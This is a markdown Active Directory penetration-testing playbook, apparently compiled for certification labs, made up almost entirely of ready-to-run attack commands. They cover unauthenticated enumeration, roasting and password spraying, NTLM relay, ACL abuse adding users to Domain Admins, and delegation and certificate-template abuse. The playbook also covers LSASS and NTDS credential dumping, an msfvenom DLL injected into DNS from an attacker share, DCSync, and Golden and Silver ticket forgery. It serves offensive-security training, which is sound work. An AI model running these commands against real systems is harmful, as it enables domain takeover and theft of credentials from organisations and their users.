# 03. Active Directory Penetration Testing Playbook

> **Legal & NDA Compliance Notice:** This playbook contains strictly general offensive security methodologies, public tool syntax, and training references for authorized penetration testing and lab environments. No proprietary INE exam content, spoilers, or flags are included.

A complete **Active Directory** exploitation reference—mapping every misconfiguration, attack technique, tool, and command from unauthenticated enumeration to **DCSync** and **Golden/Silver Tickets**.

**Core Arsenal:** `evil-winrm` · `PowerView` · `Mimikatz` · `BloodHound` · `Impacket` · `NetExec (CrackMapExec)` · `Rubeus` · `Certipy`

> **Structure per Attack Vector:** How to Identify -> Exploitation Tool -> Exact Command -> Next Step.

---

## 0) Environment Setup & Kerberos Prerequisites

```bash
export DC=10.10.10.10           # Domain Controller IP
export DOMAIN=corp.local        # Active Directory Domain Name
export DCHOST=dc01.$DOMAIN      # Domain Controller FQDN
export USER=svc-user
export PASS='Password123'

# Add Domain Controller FQDN and domain to /etc/hosts (critical for Kerberos)
echo "$DC $DCHOST $DOMAIN dc01" | sudo tee -a /etc/hosts

# Synchronize clock with the Domain Controller (prevents KRB_AP_ERR_SKEW)
sudo ntpdate $DC   # Alternative: sudo rdate -n $DC
```

**Kerberos Golden Rule:** If any Kerberos command returns `KRB_AP_ERR_SKEW`, resynchronize your clock with `ntpdate $DC`. If DNS resolution fails, always pass the **FQDN** (`dc01.corp.local`) rather than an IP address.

---

## 1) Active Directory Attack Lifecycle

```text
Unauthenticated Access
   |  SMB Null / RID Cycling / Anonymous LDAP / Kerbrute -> users.txt
   |  AS-REP Roasting (No Pre-Auth) / Password Spraying / Responder
   v
Initial Domain Credential
   |  NetExec Enumeration + BloodHound Collection -> Map Attack Paths
   v
Standard Domain User
   |  Kerberoasting / ACL Abuse / GPP / Delegation / ADCS / Privileged Groups
   v
Elevated Privileges (Local Admin on Host or DCSync Rights)
   |  Mimikatz / Impacket secretsdump -> NTLM Hashes & Kerberos Tickets
   v
Domain Admin & Persistence
   |  Golden Ticket / Silver Ticket / DCSync -> Full Domain Dominance
```

---

## 2) Phase 1 — Unauthenticated Enumeration

### 2.1 Fingerprint Domain Controller & Domain Name
```bash
nmap -p88,135,139,389,445,464,636,3268 -sV $DC     # 88 + 389 + 445 = Domain Controller
netexec smb $DC                                    # Reveals hostname, domain, OS, & SMB signing
netexec smb $DC --generate-hosts-file hosts && sudo tee -a /etc/hosts < hosts
```

### 2.2 SMB Null & Guest Sessions
```bash
netexec smb $DC -u '' -p '' --shares
netexec smb $DC -u 'guest' -p '' --shares
smbclient -L //$DC/ -N
smbmap -H $DC -u null
```

### 2.3 RID Cycling (Enumerate All Domain Users)
```bash
netexec smb $DC -u 'guest' -p '' --rid-brute 10000
impacket-lookupsid $DOMAIN/guest@$DC -no-pass | grep SidTypeUser
# Save clean usernames into users.txt
```

### 2.4 Anonymous LDAP Bind
```bash
# Query Base DN
ldapsearch -x -H ldap://$DC -s base -b '' namingContexts

# Dump all domain user accounts
ldapsearch -x -H ldap://$DC -b 'DC=corp,DC=local' '(objectClass=person)' sAMAccountName

# Check user description fields for embedded passwords
ldapsearch -x -H ldap://$DC -b 'DC=corp,DC=local' '(objectClass=user)' sAMAccountName description | grep -i -A1 description
```

### 2.5 RPC Enumeration
```bash
rpcclient -U '' -N $DC
  > enumdomusers
  > enumdomgroups
  > querydominfo
  > getdompwinfo        # Inspect password lockout policy BEFORE spraying!

enum4linux-ng -A $DC
```

### 2.6 Kerbrute Username Enumeration (Zero Account Lockout Risk)
```bash
kerbrute userenum -d $DOMAIN --dc $DC /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```
**Next Step:** Consolidate all confirmed usernames into `users.txt` for AS-REP Roasting and Password Spraying.

---

## 3) Phase 2 — Obtaining Initial Credentials

### 3.1 AS-REP Roasting (`DONT_REQ_PREAUTH`)
**Target:** Any domain user with Kerberos pre-authentication disabled.
```bash
# Unauthenticated (requires valid users.txt)
impacket-GetNPUsers $DOMAIN/ -no-pass -usersfile users.txt -dc-ip $DC -format hashcat -outputfile asrep.txt

# Authenticated (automatically queries all vulnerable accounts)
impacket-GetNPUsers $DOMAIN/$USER:$PASS -request -format hashcat -outputfile asrep.txt
netexec ldap $DC -u $USER -p $PASS --asreproast asrep.txt
```
**From Windows (Rubeus):** `Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt`  
**Offline Cracking:** `hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt`

### 3.2 Lockout-Safe Password Spraying
**Rule:** Always inspect the domain password policy (`getdompwinfo` / `--pass-pol`) before spraying to prevent account lockouts.
```bash
netexec smb $DC -u users.txt -p 'Welcome2024!' --continue-on-success
kerbrute passwordspray -d $DOMAIN --dc $DC users.txt 'Welcome2024!'

# Password spray using a discovered NTLM hash
netexec smb $DC -u users.txt -H $HASH --continue-on-success
```
**Common Corporate Patterns:** Seasonal passwords (`Summer2024!`, `Autumn2024!`, `Winter2024!`), company name + year, and `username = password`.

### 3.3 Responder (LLMNR / NBT-NS Poisoning)
```bash
sudo responder -I eth0 -wv
# Crack captured NetNTLMv2 hashes offline:
hashcat -m 5600 netntlm.txt /usr/share/wordlists/rockyou.txt
```

### 3.4 NTLM Relay (When SMB Signing is Disabled)
```bash
# Identify hosts with SMB signing disabled
netexec smb 10.10.10.0/24 --gen-relay-list relay.txt
sudo impacket-ntlmrelayx -tf relay.txt -smb2support -i
```

---

## 4) Phase 3 — Authenticated Domain Enumeration

### 4.1 NetExec Domain Sweep
```bash
netexec smb $DC -u $USER -p $PASS --users --groups --pass-pol --shares
netexec smb $DC -u $USER -p $PASS --loggedon-users
netexec smb $DC -u $USER -p $PASS -M spider_plus
netexec ldap $DC -u $USER -p $PASS --trusted-for-delegation --admin-count
```

### 4.2 BloodHound Attack Path Mapping
```bash
# Remote collection from Kali
bloodhound-python -u $USER -p $PASS -d $DOMAIN -ns $DC -c all --zip
# Or via NetExec
netexec ldap $DC -u $USER -p $PASS --bloodhound --collection All -ns $DC

# On-host collection from Windows
.\SharpHound.exe -c All -d $DOMAIN --zipfilename loot.zip
```
**Key Queries to Run in BloodHound:**
* *Shortest Path to Domain Admins* / *Find Principals with DCSync Rights*
* *Kerberoastable Users* / *AS-REP Roastable Users*
* Mark compromised users as **Owned** -> inspect **Outbound Object Control** (`GenericAll`, `WriteDACL`, `ForceChangePassword`, `AddMember`).

### 4.3 PowerView Cookbook (Windows / Evil-WinRM)
```powershell
. .\PowerView.ps1
Get-Domain ; Get-DomainSID ; Get-DomainPolicy
Get-DomainUser -Properties samaccountname,description
Get-DomainUser -SPN                                  # Kerberoastable accounts
Get-DomainUser -PreauthNotRequired                   # AS-REP roastable accounts
Get-DomainComputer -Unconstrained                    # Unconstrained delegation
Get-DomainComputer -TrustedToAuth                    # Constrained delegation
Get-DomainGroupMember 'Domain Admins'
Get-NetLocalGroupMember -ComputerName $DCHOST
Find-LocalAdminAccess                                # Enumerate hosts where user has local admin
Find-InterestingDomainAcl -ResolveGUIDs | ?{ $_.IdentityReferenceName -match 'me' }
Get-DomainObjectAcl -Identity 'target' -ResolveGUIDs
```

### 4.4 ldapdomaindump (HTML & JSON Reports)
```bash
ldapdomaindump -u "$DOMAIN\$USER" -p $PASS $DC -o ldapdump/
```

---

## 5) Phase 4 — Active Directory Exploitation Playbook

### 1. Kerberoasting
**Target:** User accounts with a Service Principal Name (`SPN`) set.
```bash
impacket-GetUserSPNs $DOMAIN/$USER:$PASS -dc-ip $DC -request -outputfile kerb.txt
netexec ldap $DC -u $USER -p $PASS --kerberoasting kerb.txt
```
```powershell
Rubeus.exe kerberoast /outfile:kerb.txt
Get-DomainUser -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv -NoTypeInformation kerb.csv
```
**Cracking:** `hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt`  
**Next Step:** Service accounts frequently hold elevated privileges or local admin rights across servers.

### 2. Group Policy Preferences (`cpassword` in SYSVOL)
**Target:** Legacy `Groups.xml` files inside `SYSVOL` containing AES-encrypted `cpassword` values.
```bash
netexec smb $DC -u $USER -p $PASS -M gpp_password
smbclient //$DC/SYSVOL -U $USER%$PASS
gpp-decrypt '<cpassword_value>'
```

### 3. Hidden Credentials in Descriptions & Shares
```bash
netexec ldap $DC -u $USER -p $PASS -M get-desc-users
manspider $DC -u $USER -p $PASS -c 'password' 'pass' 'cred'
```

### 4. ACL Abuse (Object Control)

| Delegated Right on Target | Exploitation Action |
| :--- | :--- |
| **ForceChangePassword** on User | Reset target user's password directly |
| **GenericAll / GenericWrite** on User | Targeted Kerberoasting, Targeted AS-REP Roasting, or password reset |
| **GenericAll / AddMember** on Group | Add controlled user to the privileged group |
| **GenericAll / GenericWrite** on Computer | Configure Resource-Based Constrained Delegation (RBCD) |
| **WriteDACL** on Domain Object | Grant `DCSync` privileges to controlled user |
| **WriteOwner** on Object | Take ownership -> grant `GenericAll` |

```bash
# ForceChangePassword (from Kali)
net rpc password 'targetuser' 'NewPass123!' -U "$DOMAIN"/"$USER"%"$PASS" -S $DC
bloodyAD -u $USER -p $PASS -d $DOMAIN --host $DC set password targetuser 'NewPass123!'

# AddMember to Group
net rpc group addmem 'Domain Admins' $USER -U "$DOMAIN"/"$USER"%"$PASS" -S $DC
bloodyAD -u $USER -p $PASS -d $DOMAIN --host $DC add groupMember 'Domain Admins' $USER

# WriteDACL -> Grant DCSync Rights
impacket-dacledit -action write -rights DCSync -principal $USER -target-dn 'DC=corp,DC=local' "$DOMAIN"/"$USER":"$PASS"
```
```powershell
# PowerView Equivalents (from Windows)
$p = ConvertTo-SecureString 'NewPass123!' -AsPlainText -Force
Set-DomainUserPassword -Identity targetuser -AccountPassword $p
Add-DomainGroupMember -Identity 'Domain Admins' -Members $USER
Add-DomainObjectAcl -TargetIdentity 'DC=corp,DC=local' -PrincipalIdentity $USER -Rights DCSync
```

#### Targeted Kerberoasting (GenericAll on User without SPN)
```bash
impacket-targetedKerberoast -u $USER -p $PASS -d $DOMAIN --dc-ip $DC
```

### 5. Kerberos Delegation Attacks

#### (a) Unconstrained Delegation
**Target:** Computers with `TRUSTED_FOR_DELEGATION` enabled (`Get-DomainComputer -Unconstrained`). Compromising this host allows harvesting TGTs of any user authenticating to it.
```bash
# Coerce DC authentication via Print Spooler (Printer Bug)
impacket-printerbug $DOMAIN/$USER:$PASS@$DC 'ATTACKER_IP'
# Monitor memory on compromised unconstrained host:
# Rubeus.exe monitor /interval:5
```

#### (b) Constrained Delegation
**Target:** Accounts configured with `msDS-AllowedToDelegateTo` (`Get-DomainUser -TrustedToAuth`).
```bash
# Request a Service Ticket (TGS) impersonating Administrator via S4U2Self + S4U2Proxy
impacket-getST -spn cifs/$DCHOST -impersonate Administrator -dc-ip $DC "$DOMAIN/$USER:$PASS"
export KRB5CCNAME=Administrator@cifs_$DCHOST@$DOMAIN.ccache
impacket-psexec -k -no-pass $DCHOST
```

#### (c) Resource-Based Constrained Delegation (RBCD)
**Target:** `GenericAll` or `GenericWrite` permissions over a target computer object.
```bash
# 1) Create a rogue computer account (requires ms-DS-MachineAccountQuota > 0)
impacket-addcomputer -computer-name 'EVIL$' -computer-pass 'Evil123!' "$DOMAIN/$USER:$PASS" -dc-ip $DC

# 2) Configure msDS-AllowedToActOnBehalfOfOtherIdentity on target computer
impacket-rbcd -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write "$DOMAIN/$USER:$PASS" -dc-ip $DC

# 3) Impersonate Administrator and obtain a TGS
impacket-getST -spn cifs/target.$DOMAIN -impersonate Administrator -dc-ip $DC "$DOMAIN/EVIL$:Evil123!"
export KRB5CCNAME=Administrator@cifs_target.ccache
impacket-wmiexec -k -no-pass target.$DOMAIN
```

### 6. Active Directory Certificate Services (ADCS — ESC1)
```bash
# Enumerate vulnerable certificate templates
certipy find -u $USER -p $PASS -dc-ip $DC -vulnerable -stdout

# ESC1: Request certificate specifying an arbitrary SAN / UPN (Administrator)
certipy req -u $USER -p $PASS -dc-ip $DC -ca 'CA-NAME' -template 'VulnTemplate' -upn 'administrator@corp.local'

# Authenticate using the issued .pfx to extract NT hash & TGT
certipy auth -pfx administrator.pfx -dc-ip $DC
```

### 7. Built-in Privileged Active Directory Groups

| Privileged Group | Exploitation Mechanism |
| :--- | :--- |
| **Backup Operators** | Abuse `SeBackupPrivilege` to copy `SAM`/`SYSTEM` or `NTDS.dit` |
| **Server Operators** | Modify Windows service `binPath` on DCs -> `SYSTEM` execution |
| **Account Operators** | Create/modify non-protected domain users and groups |
| **DnsAdmins** | Load malicious server-level plugin DLL into the DNS service |

```bash
# DnsAdmins DLL Injection
msfvenom -p windows/x64/exec CMD='net group "Domain Admins" attacker /add /domain' -f dll -o evil.dll
# On target DC:
# dnscmd /config /serverlevelplugindll \attacker\share\evil.dll
# sc.exe stop dns && sc.exe start dns
```

### 8. LAPS & gMSA Password Extraction
```bash
# LAPS: Read local Administrator password stored in AD
netexec ldap $DC -u $USER -p $PASS -M laps

# gMSA: Dump Group Managed Service Account NT hashes
gMSADumper.py -u $USER -p $PASS -d $DOMAIN
netexec ldap $DC -u $USER -p $PASS --gmsa
```

---

## 6) Phase 5 — Hashcat Reference Modes

| Attack / Hash Type | Mode (`-m`) | Command |
| :--- | :--- | :--- |
| AS-REP Roasting | `18200` | `hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt` |
| Kerberoasting (TGS) | `13100` | `hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt` |
| Windows NTLM | `1000` | `hashcat -m 1000 ntlm.txt /usr/share/wordlists/rockyou.txt` |
| NetNTLMv2 (Responder) | `5600` | `hashcat -m 5600 net.txt /usr/share/wordlists/rockyou.txt` |
| DCC2 (Domain Cached) | `2100` | `hashcat -m 2100 dcc2.txt /usr/share/wordlists/rockyou.txt` |

---

## 7) Phase 6 — Lateral Movement

### 7.1 Password & Pass-the-Hash Execution
```bash
# Evil-WinRM (Password & Pass-the-Hash)
evil-winrm -i $DC -u $USER -p $PASS
evil-winrm -i $DC -u Administrator -H $HASH

# Impacket Remote Execution Suite
impacket-psexec  $DOMAIN/$USER:$PASS@$DC        # Or -hashes :$HASH
impacket-wmiexec $DOMAIN/$USER:$PASS@$DC        # Stealthier (no service creation)
impacket-smbexec $DOMAIN/$USER:$PASS@$DC
impacket-atexec  $DOMAIN/$USER:$PASS@$DC 'whoami'

# NetExec Command Execution
netexec smb $DC -u Administrator -H $HASH -x 'whoami'
```

### 7.2 Overpass-the-Hash (NTLM Hash -> Kerberos TGT)
```bash
impacket-getTGT $DOMAIN/$USER -hashes :$HASH
export KRB5CCNAME=$USER.ccache
impacket-psexec -k -no-pass $DCHOST
```
```powershell
Rubeus.exe asktgt /user:$USER /rc4:$HASH /ptt
```

### 7.3 Pass-the-Ticket
```bash
export KRB5CCNAME=ticket.ccache
impacket-wmiexec -k -no-pass $DCHOST
```
```powershell
Rubeus.exe ptt /ticket:ticket.kirbi
```

---

## 8) Phase 7 — Credential Dumping

### 8.1 Mimikatz Cookbook
```text
privilege::debug
token::elevate
sekurlsa::logonpasswords                            # Dump LSASS passwords & NT hashes
sekurlsa::tickets /export                           # Export cached Kerberos tickets
lsadump::sam                                        # Dump local SAM hashes
lsadump::lsa /patch                                 # Dump LSA secrets
lsadump::dcsync /domain:corp.local /user:krbtgt     # DCSync krbtgt hash
lsadump::dcsync /domain:corp.local /user:Administrator
```
**Non-Interactive Execution inside Evil-WinRM:**
```powershell
upload mimikatz.exe
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit
```

### 8.2 Impacket `secretsdump` (Remote Dumping from Kali)
```bash
impacket-secretsdump $DOMAIN/$USER:$PASS@$DC                  # SAM + LSA secrets
impacket-secretsdump $DOMAIN/$USER:$PASS@$DC -just-dc         # Full NTDS.dit via DCSync
impacket-secretsdump $DOMAIN/$USER:$PASS@$DC -just-dc-user krbtgt
impacket-secretsdump -hashes :$HASH $DOMAIN/Administrator@$DC
```

### 8.3 Off-Host LSASS Minidump (`comsvcs.dll`)
```powershell
tasklist /fi "imagename eq lsass.exe"
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\Temp\lsass.dmp full
```
```bash
# Parse minidump offline on Kali
pypykatz lsa minidump lsass.dmp
```

### 8.4 SAM & SYSTEM Registry Hive Extraction
```powershell
reg save HKLM\SAM sam.hive
reg save HKLM\SYSTEM system.hive
```
```bash
impacket-secretsdump -sam sam.hive -system system.hive LOCAL
```

---

## 9) Phase 8 — Domain Dominance & Persistence

### 9.1 DCSync Attack
```bash
impacket-secretsdump $DOMAIN/$USER:$PASS@$DC -just-dc-user Administrator
impacket-secretsdump $DOMAIN/$USER:$PASS@$DC -just-dc-user krbtgt
```

### 9.2 Retrieve Domain SID
```bash
impacket-lookupsid $DOMAIN/$USER:$PASS@$DC | grep 'Domain SID'
# Or via PowerView: Get-DomainSID
```

### 9.3 Golden Ticket (Requires `krbtgt` NT Hash + Domain SID)
**Mechanism:** Forges a valid TGT for any user (e.g., `Administrator`) granting domain-wide access across all services.
```text
# Mimikatz
kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-XXX /krbtgt:<KRBTGT_NT_HASH> /ptt
misc::cmd
```
```bash
# Impacket (from Kali)
impacket-ticketer -nthash <KRBTGT_NT_HASH> -domain-sid S-1-5-21-XXX -domain $DOMAIN Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass $DCHOST
```

### 9.4 Silver Ticket (Requires Service/Machine NT Hash + Domain SID)
**Difference from Golden Ticket:** Forges a **TGS** for a specific service (`cifs`, `http`, `mssqlsvc`) without contacting the Domain Controller, reducing detection footprint.
```text
# Mimikatz
kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-XXX /target:server.corp.local /service:cifs /rc4:<MACHINE_OR_SVC_NT_HASH> /ptt
```
```bash
# Impacket
impacket-ticketer -nthash <MACHINE_NT_HASH> -domain-sid S-1-5-21-XXX -domain $DOMAIN -spn cifs/server.corp.local Administrator
export KRB5CCNAME=Administrator.ccache
impacket-smbexec -k -no-pass server.corp.local
```

### 9.5 Advanced Persistence Reference
| Technique | Mechanism | Tool |
| :--- | :--- | :--- |
| **Diamond Ticket** | Modifies PAC of a legitimate TGT (evades Golden Ticket anomalies) | Rubeus |
| **Skeleton Key** | Patches LSASS in memory on DC to accept a master password | Mimikatz `misc::skeleton` |
| **DSRM Abuse** | Leverages Directory Services Restore Mode local admin hash | Mimikatz |
| **AdminSDHolder** | Grants persistent ACL rights protected by SDProp | PowerView |

---

## 10) Active Directory Quick Tool Mapping

| Attack Stage / Technique | Primary Tooling |
| :--- | :--- |
| User Enumeration | `kerbrute`, `netexec`, `rpcclient`, `ldapsearch` |
| AS-REP Roasting | `impacket-GetNPUsers`, `Rubeus` |
| Kerberoasting | `impacket-GetUserSPNs`, `Rubeus`, `PowerView` |
| Password Spraying | `netexec`, `kerbrute` |
| Attack Path Mapping | `BloodHound`, `SharpHound`, `bloodhound-python` |
| ACL Abuse | `PowerView`, `bloodyAD`, `net rpc`, `impacket-dacledit` |
| GPP Decryption | `netexec -M gpp_password`, `gpp-decrypt` |
| Delegation Abuse | `impacket-getST`, `impacket-rbcd`, `Rubeus` |
| ADCS Exploitation | `certipy` |
| Credential Dumping | `Mimikatz`, `impacket-secretsdump`, `pypykatz` |
| Lateral Movement | `evil-winrm`, `impacket-psexec`, `impacket-wmiexec` |
| DCSync & Forged Tickets | `impacket-secretsdump`, `impacket-ticketer`, `Mimikatz` |

---
*Compiled by Mostafa Essam Mostafa (eCPPT) — Authorized Educational & Lab Reference Only.*
